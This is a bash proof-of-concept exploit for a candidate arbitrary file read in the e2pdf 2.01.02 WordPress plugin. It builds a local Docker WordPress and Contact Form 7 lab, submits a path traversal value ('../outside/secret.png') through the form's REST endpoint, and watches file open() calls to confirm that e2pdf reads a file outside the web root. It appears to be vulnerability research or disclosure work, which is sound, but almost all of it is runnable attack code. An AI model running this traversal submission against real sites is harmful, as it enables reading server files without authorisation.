#!/usr/bin/env bash
# e2pdf 2.01.02, image element: a visitor's form value is used as a file path (arbitrary file read, candidate).
#
# Chain: [your-message] (CF7) -> e2pdf-image element -> Helper_E2pdf_Image::get_image($value)
#        -> existence check on ABSPATH . $value (line 74) -> file_get_contents() (line 86).
#
# One file. It starts its own Docker stack (WordPress 7.2 / PHP 8.3, CF7 6.2.6, e2pdf 2.01.02 on 127.0.0.1:7004),
# runs the read test, and leaves the stack up. Re-running is safe: it removes its own containers first.
#
# Observation: an inotify watcher inside the WordPress container records every open() of the file outside the web
# root. The e2pdf source is not modified. An open() after the visitor's submission means the file was read.
# A stat-only existence check does not produce an open event.
#
# What this proves: a visitor's value makes e2pdf open a local file. It does NOT prove the file's contents reach
# the visitor. Step 5 (disclosure) needs a licensed e2pdf and is informational only. No licence check is bypassed.
#
# Run:  bash poc-e2pdf-fileread.sh
set -euo pipefail

SITE="${SITE:-http://127.0.0.1:7004}"
CF7_VERSION=6.2.6
E2PDF_VERSION=2.01.02
DIR="$(cd "$(dirname "$0")" && pwd)"
WORK="${WORK:-$DIR/work}"          # mounted at /poc in the WordPress container
mkdir -p "$WORK/mu" && chmod 755 "$WORK" "$WORK/mu"
cd "$WORK"
export COMPOSE_PROJECT_NAME=e2pdf-poc
COMPOSE=(docker compose -p e2pdf-poc -f "$WORK/docker-compose.yml")
OUTSIDE_DIR=/var/www/outside
OUTSIDE_FILE="$OUTSIDE_DIR/secret.png"
TRAVERSAL='../outside/secret.png'  # relative to ABSPATH (/var/www/html/): resolves to /var/www/outside/secret.png

# PoC-only mu-plugin: a shim for CF7 builds that call wp_scrub_utf8(), and no mail sending (the container has no SMTP).
cat > "$WORK/mu/poc-mu.php" <<'PHP'
<?php
if (!function_exists('wp_scrub_utf8')) { function wp_scrub_utf8($t) { return wp_check_invalid_utf8($t); } }
add_filter('wpcf7_skip_mail', '__return_true');
PHP

cat > "$WORK/docker-compose.yml" <<'YAML'
services:
  db:
    image: mysql:8.0
    environment: {MYSQL_ROOT_PASSWORD: root, MYSQL_DATABASE: wordpress, MYSQL_USER: wp, MYSQL_PASSWORD: wp}
    volumes: ["db:/var/lib/mysql"]
  wordpress:
    image: wordpress:7.2-php8.3-apache
    depends_on: [db]
    ports: ["127.0.0.1:7004:80"]
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: wp, WORDPRESS_DB_PASSWORD: wp, WORDPRESS_DB_NAME: wordpress}
    volumes: ["./:/poc", "./mu:/var/www/html/wp-content/mu-plugins"]
volumes:
  db:
YAML

echo "==> 0. Starting the stack"
"${COMPOSE[@]}" down -v >/dev/null 2>&1 || true
# Port 7004 can be held by a WordPress container from an earlier run. Remove only WordPress containers.
for cid in $(docker ps -aq --filter publish=7004); do
  case "$(docker inspect -f '{{.Config.Image}}' "$cid")" in
    wordpress:*) docker rm -f "$cid" >/dev/null ;;
    *) echo "port 7004 is used by another container ($cid). Stop it, then rerun."; exit 1 ;;
  esac
done
"${COMPOSE[@]}" up -d
for _ in $(seq 60); do
  "${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 && break
  sleep 2
done
sleep 5
wpcli() { "${COMPOSE[@]}" exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
"${COMPOSE[@]}" exec -T wordpress bash -c 'curl -sfLo /usr/local/bin/wp https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && chmod +x /usr/local/bin/wp' </dev/null
for i in 1 2 3 4 5; do   # the first attempt can race the database
  wpcli core install --url="$SITE" --title=Lab --admin_user=admin --admin_password='AdminPass!2026' \
    --admin_email=admin@lab.test --skip-email && break
  [ "$i" -lt 5 ] || { echo "core install failed"; exit 1; }
  sleep 5
done
wpcli plugin install contact-form-7 --version="$CF7_VERSION" --activate
wpcli plugin install e2pdf --version="$E2PDF_VERSION" --activate
"${COMPOSE[@]}" exec -T wordpress bash -c 'for d in /var/www/html/wp-content/*; do [ "$(basename "$d")" = mu-plugins ] || chown -R www-data:www-data "$d"; done' </dev/null

# Stop the watcher on exit.
trap '"${COMPOSE[@]}" exec -T wordpress pkill inotifywait >/dev/null 2>&1 || true' EXIT

echo "==> 1. Plant a PNG outside the web root ($OUTSIDE_FILE, 317x211)"
python3 - "$WORK/secret.png" <<'PY'
import struct, sys, zlib
w, h = 317, 211
raw = b"".join(b"\x00" + b"\x80" * (w * 3) for _ in range(h))
chunk = lambda t, d: struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
png = (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
       + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b""))
open(sys.argv[1], "wb").write(png)
PY
base64 -w0 "$WORK/secret.png" | "${COMPOSE[@]}" exec -T wordpress bash -c \
  "mkdir -p $OUTSIDE_DIR && base64 -d > $OUTSIDE_FILE && ls -l $OUTSIDE_FILE"

echo "==> 2. Watcher: record every open() of files in $OUTSIDE_DIR (plugin source not modified)"
"${COMPOSE[@]}" exec -T wordpress bash -c 'command -v inotifywait >/dev/null 2>&1 || { apt-get update -qq && apt-get install -y -qq inotify-tools >/dev/null; }' </dev/null
rm -f "$WORK/opens.log"
"${COMPOSE[@]}" exec -d wordpress bash -c \
  "inotifywait -m -q -e open --format '%T %f' --timefmt %s $OUTSIDE_DIR > /poc/opens.log 2>&1"
sleep 1

# Count open() events for the file so far. Missing log means zero.
opens() { local n; n=$(grep -c 'secret.png' "$WORK/opens.log" 2>/dev/null) || n=0; echo "$n"; }

echo "==> 3. Setup: CF7 form, e2pdf template with an e2pdf-image element bound to [your-message]"
cat > "$WORK/setup-fileread.php" <<'PHP'
<?php
ini_set('display_errors', '1'); error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE & ~E_WARNING);
require '/var/www/html/wp-load.php';
global $wpdb;
$form = WPCF7_ContactForm::get_template(array('title' => 'PoC file read'));
$form->set_properties(array(
    'form' => "[textarea your-message]\n[submit \"Send\"]",
    'mail' => array('active' => true, 'subject' => 'poc', 'sender' => 'poc@lab.test', 'recipient' => 'admin@lab.test',
        'body' => '[your-message]', 'attachments' => '', 'additional_headers' => '', 'use_html' => false, 'exclude_blank' => false),
    'messages' => array('mail_sent_ok' => 'Thanks.'),
));
$form->save();
$form_id = (int) $form->id();
$uid = md5(uniqid('pocfr', true));
$dir = WP_CONTENT_DIR . "/uploads/e2pdf/pdf/$uid/";
wp_mkdir_p($dir);
$objs = array(
    "1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n",
    "2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n",
    "3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << >> >> endobj\n",
    "4 0 obj << /Length 0 >> stream\n\nendstream endobj\n",
);
$pdf = "%PDF-1.4\n"; $offs = array();
foreach ($objs as $o) { $offs[] = strlen($pdf); $pdf .= $o; }
$xref = strlen($pdf);
$pdf .= "xref\n0 " . (count($objs) + 1) . "\n0000000000 65535 f \n";
foreach ($offs as $off) { $pdf .= sprintf("%010d 00000 n \n", $off); }
$pdf .= "trailer << /Size " . (count($objs) + 1) . " /Root 1 0 R >>\nstartxref\n$xref\n%%EOF\n";
file_put_contents($dir . $uid . '.pdf', $pdf);
$now = current_time('mysql', 1);
$ser = serialize(array());
$wpdb->insert($wpdb->prefix . 'e2pdf_templates', array(
    'uid' => $uid, 'pdf' => $uid, 'title' => 'poc-fr', 'name' => 'poc-fr', 'savename' => 'poc-fr',
    'created_at' => $now, 'updated_at' => $now, 'flatten' => '0', 'tab_order' => '0', 'compression' => -1,
    'optimization' => -1, 'appearance' => '0', 'width' => 612, 'height' => 792, 'extension' => 'wpcf7',
    'item' => (string) $form_id, 'item1' => '', 'item2' => '', 'format' => 'pdf', 'resample' => '100',
    'dataset_title' => '', 'dataset_title1' => '', 'dataset_title2' => '', 'button_title' => '', 'dpdf' => '',
    'inline' => '0', 'auto' => '0', 'rtl' => '0', 'font_processor' => '0', 'password' => '', 'owner_password' => '',
    'permissions' => $ser, 'access_check' => '0', 'hooks' => '', 'meta_title' => '', 'meta_subject' => '',
    'meta_author' => '', 'meta_keywords' => '', 'lang_code' => '', 'font' => 'helvetica', 'font_size' => '12',
    'font_color' => '#000000', 'line_height' => '1', 'text_align' => 'left', 'fonts' => $ser, 'attachments' => '',
    'trash' => '0', 'activated' => '1', 'locked' => '0', 'author' => 1, 'properties' => $ser, 'actions' => $ser,
));
$tpl = (int) $wpdb->insert_id;
$wpdb->insert($wpdb->prefix . 'e2pdf_pages', array('page_id' => 0, 'template_id' => $tpl, 'properties' => $ser, 'actions' => $ser, 'revision_id' => 0));
$wpdb->insert($wpdb->prefix . 'e2pdf_elements', array(
    'page_id' => 0, 'template_id' => $tpl, 'element_id' => 1, 'name' => 'img', 'type' => 'e2pdf-image',
    'top' => 100, 'left' => 50, 'width' => 200, 'height' => 150, 'value' => '[your-message]',
    'properties' => $ser, 'actions' => $ser, 'revision_id' => 0,
));
$form = wpcf7_contact_form($form_id);
$props = $form->get_properties();
$props['mail']['attachments'] = '[e2pdf-attachment id="' . $tpl . '"]';
$props['messages']['mail_sent_ok'] = 'Thanks. [e2pdf-download id="' . $tpl . '"]';
$form->set_properties($props);
$form->save();
echo "FORM=$form_id\nTEMPLATE=$tpl\n";
PHP
SETUP="$("${COMPOSE[@]}" exec -T -u www-data wordpress php /poc/setup-fileread.php </dev/null)" || { echo "$SETUP"; exit 1; }
FORM="$(sed -n 's/^FORM=//p' <<<"$SETUP")"
TPL="$(sed -n 's/^TEMPLATE=//p' <<<"$SETUP")"
[ -n "$FORM" ] && [ -n "$TPL" ] || { echo "setup failed: $SETUP"; exit 1; }
echo "form=$FORM template=$TPL"

submit() {  # a visitor message, as the browser sends it
  curl -s -X POST "$SITE/?rest_route=/contact-form-7/v1/contact-forms/$FORM/feedback" \
    -F "_wpcf7=$FORM" -F "_wpcf7_version=$CF7_VERSION" -F "_wpcf7_locale=en_US" \
    -F "_wpcf7_unit_tag=wpcf7-f${FORM}-p0-o1" -F "_wpcf7_container_post=0" --form-string "your-message=$1"
}

echo "==> 4. Attack: the visitor sends a traversal path to an existing file outside the web root"
B=$(opens)
submit "$TRAVERSAL" > "$WORK/attack.json"; sleep 3
A=$(( $(opens) - B ))
echo "response: $(head -c 160 "$WORK/attack.json")"
echo "open() events on secret.png after the submission: $A"

echo "==> 5. Disclosure (needs a licensed e2pdf; informational, not a bypass)"
DL="$(python3 -c 'import html, json, re, sys
m = re.search(r"href=\"([^\"]*e2pdf-download[^\"]*)\"", json.load(open(sys.argv[1])).get("message", ""))
print(html.unescape(m.group(1)) if m else "")' "$WORK/attack.json" 2>/dev/null || true)"
PDF="e2pdf licence required"
if [ -n "$DL" ]; then
  curl -s -o "$WORK/out.pdf" "$DL" || true
  # 317x211 in the PDF means the file's content was rendered. Check out.pdf by eye as well.
  if grep -aq '/Width 317' "$WORK/out.pdf" && grep -aq '/Height 211' "$WORK/out.pdf"; then PDF=yes; fi
  echo "saved $WORK/out.pdf"
else
  echo "no download link in the response (licence gate or mail not sent)"
fi

echo
echo "open_events=$A  disclosure=$PDF"
if [ "$A" -ge 1 ]; then
  echo "RESULT: a visitor's form value made e2pdf open a local file outside the web root (candidate arbitrary file read). Disclosure: $PDF."
  exit 0
fi
echo "RESULT: not confirmed. Check $WORK/opens.log and the response above."
exit 1